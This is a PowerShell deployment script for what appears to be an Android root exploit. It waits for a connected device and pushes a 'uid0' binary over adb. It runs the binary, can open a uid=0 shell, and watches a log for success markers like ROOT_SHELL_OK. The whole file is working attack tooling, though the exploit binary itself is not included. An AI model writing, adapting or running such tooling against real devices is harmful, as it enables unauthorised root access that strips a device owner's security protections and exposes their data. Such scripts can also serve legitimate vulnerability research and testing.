# Pushes the binary, runs the exploit on the device and waits for the verdict.
#
#   .\scripts\deploy.ps1                      # build\out\uid0, normal run
#   .\scripts\deploy.ps1 -Arg shell           # drop into a uid=0 shell
#   .\scripts\deploy.ps1 -Arg --check         # precheck only, no trigger
#
# -Adb points at the adb executable (default: the one on PATH).
[CmdletBinding()]
param(
    [string]$Adb = "adb",
    [string]$Device = "",
    [string]$Binary = "",
    [string]$Arg = "",
    [int]$WaitSeconds = 360
)

$ErrorActionPreference = "Stop"
$repo = Split-Path $PSScriptRoot -Parent
if (-not $Binary) { $Binary = Join-Path $repo "out\uid0" }
if (-not (Test-Path $Binary)) { throw "binary not found: $Binary (run build.ps1 first)" }

$adbArgs = @()
if ($Device) { $adbArgs = @("-s", $Device) }
$dir = "/data/local/tmp/cve98260"

& $Adb @adbArgs wait-for-device
for ($i = 0; $i -lt 120; $i++) {
    $state = (& $Adb @adbArgs get-state 2>$null) -join ""
    $boot = (& $Adb @adbArgs shell getprop sys.boot_completed 2>$null) -join ""
    if ($state.Trim() -eq "device" -and $boot.Trim() -eq "1") { break }
    Start-Sleep -Seconds 2
}

Write-Output "[host] pushing $Binary"
& $Adb @adbArgs shell "mkdir -p $dir"
& $Adb @adbArgs push $Binary "$dir/uid0"
& $Adb @adbArgs shell "chmod 755 $dir/uid0; rm -f $dir/run.log"

if ($Arg -eq "shell") {
    Write-Output "[host] exploit runs first, then a uid=0 shell opens"
    & $Adb @adbArgs shell "cd $dir && ./uid0 shell"
    exit $LASTEXITCODE
}

if ($Arg) {
    $cmd = "cd $dir && ./uid0 $Arg"
    Write-Output "[host] running: $cmd"
    & $Adb @adbArgs shell $cmd
    exit $LASTEXITCODE
}

& $Adb @adbArgs shell "cd $dir && ./uid0 > run.log 2>&1 < /dev/null &"
Write-Output "[host] started, watching run.log"

$done = $false
for ($i = 0; $i -lt [math]::Ceiling($WaitSeconds / 2); $i++) {
    Start-Sleep -Seconds 2
    $log = (& $Adb @adbArgs shell "cat $dir/run.log 2>/dev/null") -join "`n"
    if ($log -match "PARKED=1|reaped status=0x0\b|ROOT_SHELL_OK") { $done = $true; break }
}
& $Adb @adbArgs shell "cat $dir/run.log"
if (-not $done) { Write-Output "[host] no final marker within $WaitSeconds s" }
